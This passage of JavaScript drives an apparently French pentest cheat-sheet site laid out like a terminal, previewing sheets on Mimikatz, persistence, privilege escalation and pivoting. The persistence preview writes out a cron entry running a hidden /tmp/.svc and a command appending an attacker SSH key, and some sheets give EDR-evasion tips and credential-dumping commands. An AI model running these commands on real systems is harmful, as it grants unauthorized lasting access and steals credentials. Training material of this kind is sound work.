        sections: [ { h: "Résumé", code: "Aide-mémoire opérationnel pour Wireshark et tshark : capture ciblée, filtres d'affichage avancés, analyse TCP/TLS/HTTP, suivi de flux, statistiques, extraction d'objets, déchiffrement TLS, analyse Wi-Fi et automatisation en ligne de commande. Pensé pour l'analyse de trafic en test d'intrusion, en forensic réseau et en dépannage. Tous les exemples utilisent des adresses de documentation (10.0.0.0/8, 192.0.2.0/24, example.com)." }, { h: "Concepts clés", code: "• Filtre de capture (syntaxe BPF, appliqué *avant* l'écriture) → réduit le volume capturé. Non modifiable a posteriori.\n• Filtre d'affichage (syntaxe Wireshark, appliqué *après*) → masque sans jeter. Modifiable à volonté.\n• --" }, { h: "Aperçu · 1 commande", code: "host 192.0.2.10 # tout le trafic de/vers cet hôte\nnet 10.0.0.0/8 # un sous-réseau\nport 443 # un port (src ou dst)\nportrange 8000-8100 # plage de ports\ntcp port 80 and host 192.0.2.10 # combinaison\nnot arp and not stp # exclure du bruit" } ] }
    } },
    "08-post-exploitation": { dir: true, children: {
      "mimikatz.md": { title: "Mimikatz — Cheat Sheet", tags: "#cybersecurite #pentest #mimikatz",
        desc: "Mimikatz extrait des secrets d'authentification de la mémoire et des bases Windows :",
        sections: [ { h: "Résumé", code: "Mimikatz extrait des secrets d'authentification de la mémoire et des bases Windows : mots de passe, hashes NTLM, tickets Kerberos. C'est l'outil de référence post-compromission pour le déplacement latéral. Cette fiche couvre les commandes clés (sekurlsa, lsadump), Pass-the-Hash et les tickets Kerberos. À utiliser uniquement sur des systèmes autorisés — nécessite des droits administrateur/SYSTEM." }, { h: "Concepts clés", code: "• Droits requis : administrateur local puis SYSTEM + SeDebugPrivilege pour lire LSASS.\n• LSASS : le processus qui garde les identifiants en mémoire.\n• NTLM hash : suffit pour Pass-the-Hash (pas besoin du mot de passe en clair).\n• Protections : Credential Guard, LSA Protection (RunAsPPL) et l'EDR peuvent bloquer/détecter." }, { h: "Aperçu · 1 commande", code: "privilege::debug        :: activer SeDebugPrivilege (doit répondre \"OK\")\ntoken::elevate          :: passer en SYSTEM\nlog mimikatz.log        :: journaliser la sortie" } ] },
      "persistance.md": { title: "Persistance — Linux & Windows", tags: "#cybersecurite #pentest #persistance",
        desc: "La persistance maintient un accès après reboot ou changement de mot de passe.",
        sections: [ { h: "Résumé", code: "La persistance maintient un accès après reboot ou changement de mot de passe. En pentest, elle démontre l'impact et sert au red team — toujours documentée et nettoyée en fin de mission. Cette fiche couvre les mécanismes Linux (cron, services, clés SSH) et Windows (Run keys, tâches planifiées, services), ainsi que le nettoyage. À réaliser uniquement dans le périmètre autorisé." }, { h: "Concepts clés", code: "• Persistance = impact : prouve qu'un accès durable était possible.\n• Traçabilité : noter chaque fichier/clé/tâche pour un nettoyage complet.\n• Privilège : certains vecteurs exigent root/SYSTEM, d'autres non.\n• Discrétion : noms plausibles, éviter les emplacements surveillés par l'EDR." }, { h: "Aperçu · 1 commande", code: "# 1) Cron (utilisateur ou root)\n(crontab -l 2>/dev/null; echo \"*/10 * * * * /tmp/.svc >/dev/null 2>&1\") | crontab -\n\n# 2) Clé SSH (accès durable)\nmkdir -p ~/.ssh && echo \"ssh-ed25519 AAAA... attaquant\" >> ~/.ssh/authorized_keys" } ] },
      "privesc-linux.md": { title: "Élévation de Privilèges — Linux", tags: "#cybersecurite #pentest #privesc",
        desc: "Après un accès initial à faible privilège, l'escalade Linux vise à obtenir root.",
        sections: [ { h: "Résumé", code: "Après un accès initial à faible privilège, l'escalade Linux vise à obtenir root. Cette fiche couvre l'énumération (manuelle et automatisée via LinPEAS), les vecteurs classiques — sudo mal configuré, binaires SUID/GTFOBins, tâches cron, capabilities, chemins modifiables, noyau — et la méthode de tri. À réaliser uniquement sur des systèmes autorisés." }, { h: "Concepts clés", code: "• Énumération d'abord : 90 % de l'escalade est de la lecture d'infos.\n• GTFOBins : base de binaires détournables (sudo/SUID/capabilities) pour obtenir un shell ou lire/écrire en root.\n• SUID : un binaire SUID root s'exécute avec les droits de root.\n• Chemin modifiable : si un script root exécute un binaire via PATH relatif, on peut l'usurper." }, { h: "Aperçu · 1 commande", code: "id; sudo -l                      # mes droits, ce que je peux en sudo\nuname -a; cat /etc/os-release    # noyau / distribution\ncat /etc/passwd | grep -v nologin\nfind / -perm -4000 -type f 2>/dev/null       # binaires SUID\nfind / -writable -type d 2>/dev/null | grep -vE \"/proc|/sys\"\ngetcap -r / 2>/dev/null          # capabilities" } ] },
      "privesc-windows.md": { title: "Élévation de Privilèges — Windows", tags: "#cybersecurite #pentest #privesc",
        desc: "L'escalade Windows vise SYSTEM ou un compte administrateur à partir d'un accès limité.",
        sections: [ { h: "Résumé", code: "L'escalade Windows vise SYSTEM ou un compte administrateur à partir d'un accès limité. Cette fiche couvre l'énumération (WinPEAS), les vecteurs classiques — services mal configurés, privilèges de jetons, tâches planifiées, secrets stockés, chemins de service non cités — et les outils d'exploitation. À réaliser uniquement sur des systèmes autorisés." }, { h: "Concepts clés", code: "• SYSTEM = objectif : compte le plus privilégié de la machine.\n• Jetons (tokens) : SeImpersonatePrivilege permet souvent SYSTEM (famille « Potato »).\n• Service mal configuré : binaire modifiable ou chemin non cité = exécution en tant que service (souvent SYSTEM).\n• WinPEAS automatise la découverte de tous ces vecteurs." }, { h: "Aperçu · 1 commande", code: "whoami /all                      :: utilisateur, groupes, PRIVILÈGES\nsysteminfo                       :: OS, correctifs (KB)\nnet user; net localgroup administrators\nipconfig /all; route print; netstat -ano" } ] }
    } },
    "09-pivoting": { dir: true, children: {
      "pivoting-tunneling.md": { title: "Pivoting & Tunneling — proxychains · SSH · chisel · socat", tags: "#cybersecurite #pentest #pivoting",
        desc: "Le pivoting utilise une machine compromise comme relais pour atteindre un réseau interne…",
        sections: [ { h: "Résumé", code: "Le pivoting utilise une machine compromise comme relais pour atteindre un réseau interne inaccessible directement. Cette fiche couvre le tunneling SSH (local, remote, dynamic), proxychains, chisel (quand SSH n'est pas dispo) et socat (redirection de ports). Technique clé pour progresser en profondeur. À réaliser uniquement dans le périmètre autorisé." }, { h: "Concepts clés", code: "• Local forward (-L) : exposer *chez moi* un service accessible depuis le pivot.\n• Remote forward (-R) : exposer *sur le pivot* un service de chez moi (utile derrière NAT).\n• Dynamic (-D) : créer un proxy SOCKS → router n'importe quel outil via proxychains.\n• SOCKS + proxychains : le moyen le plus souple d'atteindre tout un sous-réseau interne." }, { h: "Aperçu · 1 commande", code: "# Local : accéder à un service interne (10.1.1.5:3306) via le pivot\nssh -L 3306:10.1.1.5:3306 user@pivot\n#  -> mysql -h 127.0.0.1 -P 3306\n\n# Remote : exposer mon service local sur le pivot (reverse)\nssh -R 8080:127.0.0.1:80 user@pivot" } ] }
    } },
    "10-methodologie": { dir: true, children: {
      "methodologie-pentest.md": { title: "Méthodologie de Pentest — les 5 phases", tags: "#cybersecurite #pentest #methodologie",
        desc: "Un test d'intrusion suit une démarche structurée en cinq phases, du cadrage au rapport.",
        sections: [ { h: "Résumé", code: "Un test d'intrusion suit une démarche structurée en cinq phases, du cadrage au rapport. Cette fiche sert de fil conducteur et de checklist, et relie chaque phase aux fiches outils du pack. Elle rappelle aussi le cadre légal : tout pentest repose sur une autorisation écrite et un périmètre défini." }, { h: "Aperçu · 1 commande", code: "- OSINT, DNS, sous-domaines, employés, technologies\n- Objectif : cartographier la surface d'attaque\n- Fiches : OSINT · Énumération DNS" } ] },
      "template-rapport.md": { title: "Template de Rapport de Pentest", tags: "#cybersecurite #pentest #rapport",
        desc: "Le rapport est le livrable final — c'est lui que le client paie et utilise pour corriger.",
        sections: [ { h: "Résumé", code: "Le rapport est le livrable final — c'est lui que le client paie et utilise pour corriger. Cette fiche fournit une structure réutilisable, une échelle de criticité, un modèle de fiche de vulnérabilité et les bonnes pratiques de rédaction (résumé exécutif clair, preuves reproductibles, remédiation actionnable)." }, { h: "Aperçu · 1 commande", code: "1. Page de garde        : client, périmètre, dates, auteur (AGXNY), confidentialité\n2. Résumé exécutif      : pour la direction — risques clés, posture globale, sans jargon\n3. Périmètre & méthode  : scope, hypothèses, limites, référentiel (PTES/OWASP), dates\n4. Synthèse des risques : tableau des vulnérabilités par criticité\n5. Détails techniques   : une fiche par vulnérabilité (voir modèle ci-dessous)\n6. Remédiation          : plan priorisé (quoi corriger d'abord)" } ] }
    } }
  };

  // Centres des zones en coordonnées du canevas. L'origine (0, 0) est le centre
  // du terminal : la racine est au-dessus, les dossiers à gauche et à droite,
  // linux en dessous.
  var LAYOUT = {
    "root": { x: 0, y: -120 },
    "00-fondations": { x: -1080, y: 360 },
    "01-reconnaissance": { x: -360, y: 360 },
    "02-scanning-enumeration": { x: 360, y: 360 },
    "03-analyse-vulnerabilites": { x: 1080, y: 360 },
    "04-web": { x: -1080, y: 980 },
    "05-mots-de-passe": { x: -360, y: 980 },
    "06-exploitation": { x: 360, y: 980 },
    "07-reseau-wifi": { x: 1080, y: 980 },
    "08-post-exploitation": { x: -720, y: 1560 },
    "09-pivoting": { x: 0, y: 1560 },
    "10-methodologie": { x: 720, y: 1560 }
  };

  // ---------- Éléments ----------
  var $ = function (id) { return document.getElementById(id); };
  var stage = $("stage"), world = $("world"), logEl = $("log"), input = $("in"), ps = $("ps");
  var readerEl = $("reader"), rbody = $("rbody"), rpath = $("rpath"), zv = $("zv");
  var cwd = [], history = [], histIdx = 0;
  var view = { s: 1, x: 0, y: 0 };   // zoom et translation du canevas (px écran)

  function isDir(n) { return !!(n && n.dir === true); }
  function isDoc(n) { return !!(n && n.title !== undefined); }
  function nodeAt(parts) {
    var n = { dir: true, children: FS };
    for (var i = 0; i < parts.length; i++) {
      if (!isDir(n) || !(parts[i] in n.children)) return undefined;
      n = n.children[parts[i]];
    }
    return n;
  }
  function resolve(arg) {
    var base = arg.charAt(0) === "/" ? [] : cwd.slice();
    arg.split("/").forEach(function (p) {
      if (!p || p === ".") return;
      if (p === "~") { base = []; return; }
      if (p === "..") { base.pop(); return; }
      base.push(p);
    });
    return base;
  }
  function pathStr(parts) { return "~/cyber" + (parts.length ? "/" + parts.join("/") : ""); }
  function sortedKeys(n) {
    return Object.keys(n.children).sort(function (a, b) {
      var da = isDir(n.children[a]), db = isDir(n.children[b]);
      return da === db ? a.localeCompare(b) : (da ? -1 : 1);
    });
  }
  function el(tag, cls, text) {
    var e = document.createElement(tag);
    if (cls) e.className = cls;
    if (text !== undefined) e.textContent = text;
    return e;
  }

  // ---------- Construction du canevas ----------
  function fiche(label, desc, tag, onOpen) {
    var f = el("div", "fiche");
    f.tabIndex = 0; f.setAttribute("role", "button");
    f.appendChild(el("div", "t", label));
    if (desc) f.appendChild(el("div", "d", desc));
    if (tag) f.appendChild(el("div", "g", tag));
    f.addEventListener("click", onOpen);
    f.addEventListener("keydown", function (e) { if (e.key === "Enter") onOpen(); });
    return f;
  }
  function buildZone(key, title, items, buy) {
    var pos = LAYOUT[key];
    var z = el("section", "zone");
    z.style.left = pos.x + "px";
    z.style.top = pos.y + "px";
    var lab = el("span", "lab", title);
    lab.addEventListener("click", function () { cd(key === "root" ? [] : [key]); });
    z.appendChild(lab);
    var g = el("div", "grid");
    items.forEach(function (it) { g.appendChild(it); });
    z.appendChild(g);
    world.appendChild(z);
  }
  function buildSpace() {
    world.textContent = "";
    var rootItems = [
      fiche("LISEZMOI.txt", FS["LISEZMOI.txt"].desc, null, function () { openFile(["LISEZMOI.txt"]); }),
      fiche("Pack complet", "Toutes les cheat sheets en PDF + coffre Obsidian.", SHOP_URL ? "acheter →" : "bientôt", function () { if (SHOP_URL) window.open(SHOP_URL, "_blank", "noopener"); })
    ];
    if (SHOP_URL) rootItems[1].classList.add("buy");
    buildZone("root", "cyber/", rootItems);

    sortedKeys({ children: FS }).forEach(function (k) {
      if (!isDir(FS[k])) return;
      var items = sortedKeys(FS[k]).map(function (f) {
        var doc = FS[k].children[f];
        return fiche(doc.title || f, doc.desc || "", doc.tags || "", function () { openFile([k, f]); });
      });
      buildZone(k, k + "/", items);
    });
  }

  // ---------- Vue : pan & zoom ----------
  function applyView(animate) {
    if (MOBILE.matches) return;
    world.classList.toggle("anim", !!animate);
    world.style.transform = "translate(" + view.x + "px," + view.y + "px) scale(" + view.s + ")";
    zv.textContent = Math.round(view.s * 100) + "%";
  }
  var TERM_H = 250;
  function canvasMidY() { return Math.max(170, (window.innerHeight - TERM_H) / 2); }
  function centerOn(x, y, s, animate) {
    view.s = s;
    view.x = window.innerWidth / 2 - x * s;
    view.y = canvasMidY() - y * s;
    applyView(animate);
  }
  function resetView(animate) {
    var s = window.innerWidth < 1100 ? 0.68 : 0.82;
    view.s = s;
    view.x = window.innerWidth / 2;
    view.y = 150 + 120 * s;
    applyView(animate);
  }
  function zoomAt(factor, cx, cy) {
    var ns = Math.min(2.2, Math.max(0.35, view.s * factor));
    var k = ns / view.s;
    view.x = cx - (cx - view.x) * k;
    view.y = cy - (cy - view.y) * k;
    view.s = ns;
    applyView(false);
  }
  function focusZone(key) {
    var p = LAYOUT[key];
    centerOn(p.x, p.y, Math.max(view.s, 0.9), true);
  }

  var drag = null;
  stage.addEventListener("pointerdown", function (e) {
    if (MOBILE.matches || e.button !== 0) return;
    if (e.target.closest(".term, .reader, .zoomctl, .top, a, button, .fiche, .lab")) return;
    // Empêche la sélection de texte pendant le glisser
    e.preventDefault();
    drag = { x: e.clientX, y: e.clientY, moved: false };
  });
  window.addEventListener("pointermove", function (e) {
    if (!drag) return;
    var dx = e.clientX - drag.x, dy = e.clientY - drag.y;
    if (!drag.moved && Math.abs(dx) + Math.abs(dy) < 4) return;
    drag.moved = true;
    if (window.getSelection) window.getSelection().removeAllRanges();
    stage.classList.add("dragging");
    drag.x = e.clientX; drag.y = e.clientY;
    view.x += dx; view.y += dy;
    applyView(false);
  });
  window.addEventListener("pointerup", function () {
    drag = null;
    stage.classList.remove("dragging");
  });
  stage.addEventListener("wheel", function (e) {
    if (MOBILE.matches) return;
    e.preventDefault();
    zoomAt(Math.exp(-e.deltaY * 0.0015), e.clientX, e.clientY);
  }, { passive: false });
  $("zp").addEventListener("click", function () { zoomAt(1.2, window.innerWidth / 2, window.innerHeight / 2); });
  $("zm").addEventListener("click", function () { zoomAt(1 / 1.2, window.innerWidth / 2, window.innerHeight / 2); });
  $("zh").addEventListener("click", function () { resetView(true); });

  // ---------- Journal ----------
  function out(text, cls) {
    String(text).split("\n").forEach(function (line) {
      logEl.appendChild(el("div", cls || "", line));
    });
    while (logEl.children.length > 80) logEl.removeChild(logEl.firstChild);
    logEl.scrollTop = logEl.scrollHeight;
  }
  function echo(cmd) {
    var d = el("div", "echo");
    d.appendChild(el("b", "", "GUEST@SYNCWAVS:" + pathStr(cwd) + "$"));
    d.appendChild(document.createTextNode(" " + cmd));
    logEl.appendChild(d);
  }

  // ---------- Lecteur ----------
  function copyBtn(text) {
    var b = el("button", "", "copier"); b.type = "button";
    b.addEventListener("click", function () {
      var done = function () { b.textContent = "copié ✓"; setTimeout(function () { b.textContent = "copier"; }, 1400); };
      if (navigator.clipboard) navigator.clipboard.writeText(text).then(done, done); else done();
    });
    return b;
  }
  function openReader(parts, doc) {
    rpath.textContent = "~/cyber/" + parts.join("/");
    rbody.textContent = "";
    rbody.appendChild(el("h2", "", doc.title));
    rbody.appendChild(el("p", "desc", doc.desc));
    doc.sections.forEach(function (s) {
      rbody.appendChild(el("div", "sh", "## " + s.h));
      var cb = el("div", "cb");
      cb.appendChild(el("pre", "", s.code));
      cb.appendChild(copyBtn(s.code));
      rbody.appendChild(cb);
    });
    var offer = el("div", "offer");
    offer.appendChild(el("span", "", "Aperçu gratuit · le pack complet contient tous les documents."));
    if (SHOP_URL) {
      var a = el("a", "", "Pack complet →"); a.href = SHOP_URL; a.target = "_blank"; a.rel = "noopener";
      offer.appendChild(a);
    } else {
      offer.appendChild(el("span", "", "Pack complet bientôt disponible"));
    }
    rbody.appendChild(offer);
    readerEl.hidden = false;
    readerEl.querySelector(".rcard").scrollTop = 0;
  }
  function openTxt(parts, node) {
    rpath.textContent = "~/cyber/" + parts.join("/");
    rbody.textContent = "";
    rbody.appendChild(el("pre", "plain", node.txt));
    readerEl.hidden = false;
  }
  function closeReader() { readerEl.hidden = true; }
  function openFile(parts) {
    var n = nodeAt(parts);
    if (isDoc(n)) openReader(parts, n);
    else if (n && n.txt) openTxt(parts, n);
  }

  // ---------- Navigation ----------
  function cd(dest) {
    cwd = dest;
    setPrompt();
    focusZone(dest.length ? dest[0] : "root");
  }
  function setPrompt() { ps.textContent = "GUEST@SYNCWAVS:" + pathStr(cwd) + "$"; }

  var HELP = [
    "Commandes :",
    "  help            cette aide",
    "  ls [dossier]    liste le contenu",
    "  cd <dossier>    va vers un dossier (cd .. remonte, cd ~ revient)",
    "  cat <fichier>   ouvre un document",
    "  tree            arborescence",
    "  pwd             chemin courant",
    "  whoami          utilisateur courant",
    "Tab complète les noms. Seules ces commandes sont disponibles.",
    "  clear           efface le journal",
    "Glisser pour naviguer, molette pour zoomer, esc pour fermer ou remonter."
  ].join("\n");

  function treeText(node, prefix, acc) {
    sortedKeys(node).forEach(function (k, i, arr) {
      var last = i === arr.length - 1, child = node.children[k], dir = isDir(child);
      acc.push(prefix + (last ? "└── " : "├── ") + k + (dir ? "/" : ""));
      if (dir) treeText(child, prefix + (last ? "    " : "│   "), acc);
    });
    return acc;
  }

  function run(raw) {
    var cmd = raw.trim();
    if (!cmd) return;
    history.push(cmd); histIdx = history.length;
    echo(cmd);
    var parts = cmd.split(/\s+/);
    var name = parts[0].toLowerCase();
    var arg = parts.slice(1).join(" ");

    switch (name) {
      case "help": case "commandes": case "aide": out(HELP); break;
      case "clear": logEl.textContent = ""; break;
      case "pwd": out(pathStr(cwd)); break;
      case "whoami": out("guest"); break;
      case "ls": {
        var target = arg ? nodeAt(resolve(arg)) : nodeAt(cwd);
        if (!isDir(target)) { out("ls: " + arg + " : dossier introuvable", "warn"); break; }
        out(sortedKeys(target).map(function (k) { return isDir(target.children[k]) ? k + "/" : k; }).join("   ") || "(vide)");
        break;
      }
      case "tree": out(["cyber/"].concat(treeText({ dir: true, children: FS }, "", [])).join("\n")); break;
      case "cd": {
        var dest = arg ? resolve(arg) : [];
        if (isDir(nodeAt(dest))) cd(dest);
        else out("cd: " + arg + " : dossier introuvable", "warn");
        break;
      }
      case "cat": {
        if (!arg) { out("cat: fichier manquant", "warn"); break; }
        var fp = resolve(arg), fn = nodeAt(fp);
        if (isDir(fn)) out("cat: " + arg + " : est un dossier", "warn");
        else if (!fn) out("cat: " + arg + " : fichier introuvable", "warn");
        else openFile(fp);
        break;
      }
      default:
        out(name + ": commande introuvable. Tape help.", "warn");
    }
    logEl.scrollTop = logEl.scrollHeight;
    input.focus();
  }

  // ---------- Événements ----------
  $("form").addEventListener("submit", function (e) {
    e.preventDefault();
    var v = input.value; input.value = ""; run(v);
  });
  // Complétion (Tab) : noms du dossier courant ou du chemin tapé
  function complete() {
    var m = input.value.split(/\s+/);
    if (m.length < 2) return;
    var cmdName = m[0].toLowerCase();
    var last = m[m.length - 1];
    var dirPart = "", base = last;
    var slash = last.lastIndexOf("/");
    if (slash >= 0) { dirPart = last.slice(0, slash + 1); base = last.slice(slash + 1); }
    var dirNode = nodeAt(resolve(dirPart || "."));
    if (!isDir(dirNode)) return;
    var keys = sortedKeys(dirNode).filter(function (k) { return k.indexOf(base) === 0; });
    if (cmdName === "cd") keys = keys.filter(function (k) { return isDir(dirNode.children[k]); });
    if (keys.length === 1) {
      var k = keys[0];
      m[m.length - 1] = dirPart + k + (isDir(dirNode.children[k]) ? "/" : "");
      input.value = m.join(" ");
    } else if (keys.length > 1) {
      out(keys.map(function (k) { return isDir(dirNode.children[k]) ? k + "/" : k; }).join("   "));
    }
  }

  input.addEventListener("keydown", function (e) {
    if (e.key === "Enter") {
      // Exécution directe : ne dépend pas de la soumission du formulaire
      // (bloquée dans certains aperçus / iframes sandboxés)
      e.preventDefault();
      var v = input.value; input.value = "";
      run(v);
      return;
    }
    if (e.key === "Tab") { e.preventDefault(); complete(); return; }
    if (e.key === "ArrowUp") {
      if (histIdx > 0) { histIdx--; input.value = history[histIdx]; }
      e.preventDefault();
    } else if (e.key === "ArrowDown") {
      histIdx = Math.min(history.length, histIdx + 1);
      input.value = history[histIdx] || "";
      e.preventDefault();
    }
  });
  $("rx").addEventListener("click", closeReader);
  readerEl.addEventListener("click", function (e) { if (e.target === readerEl) closeReader(); });
  document.addEventListener("keydown", function (e) {
    if (e.key === "Escape") {
      if (!readerEl.hidden) { closeReader(); return; }
      if (cwd.length) cd([]);
      return;
    }
    // Flèches : déplacer le canevas quand on n'écrit pas dans le terminal
    if (!readerEl.hidden || e.target === input || MOBILE.matches) return;
    var step = 80, moved = true;
    if (e.key === "ArrowLeft") view.x += step;
    else if (e.key === "ArrowRight") view.x -= step;
    else if (e.key === "ArrowUp") view.y += step;
    else if (e.key === "ArrowDown") view.y -= step;
    else moved = false;
    if (moved) { e.preventDefault(); applyView(false); return; }
    // Frappe directe : donner le focus au terminal
    // Frappe hors du champ : envoyer le caractère dans la ligne de commande
    if (e.key.length === 1 && !e.ctrlKey && !e.metaKey && !e.altKey) {
      e.preventDefault();
      input.focus();
      input.value += e.key;
      return;
    }
    if (e.key === "Enter" && e.target !== input) input.focus();
  });
  document.querySelector(".term").addEventListener("click", function () { input.focus(); });
  window.addEventListener("resize", function () { if (!MOBILE.matches) applyView(false); });
  MOBILE.addEventListener && MOBILE.addEventListener("change", function () { applyView(false); });

  // ---------- Boutons de commandes (toujours visibles) ----------
  var CMDS = [
    { label: "help", run: "help" },
    { label: "ls", run: "ls" },
    { label: "tree", run: "tree" },
    { label: "pwd", run: "pwd" },
    { label: "whoami", run: "whoami" },
    { label: "cd …", type: "cd " },
    { label: "cat …", type: "cat " },
    { label: "clear", run: "clear" }
  ];
  CMDS.forEach(function (c) {
    var b = el("button", "", c.label); b.type = "button";
    b.addEventListener("click", function () {
      if (c.run) run(c.run);
      else { input.value = c.type; input.focus(); }
    });
    $("cmds").appendChild(b);
  });

  // ---------- Démarrage ----------
  buildSpace();
  setPrompt();
  resetView(false);
  input.focus();
})();
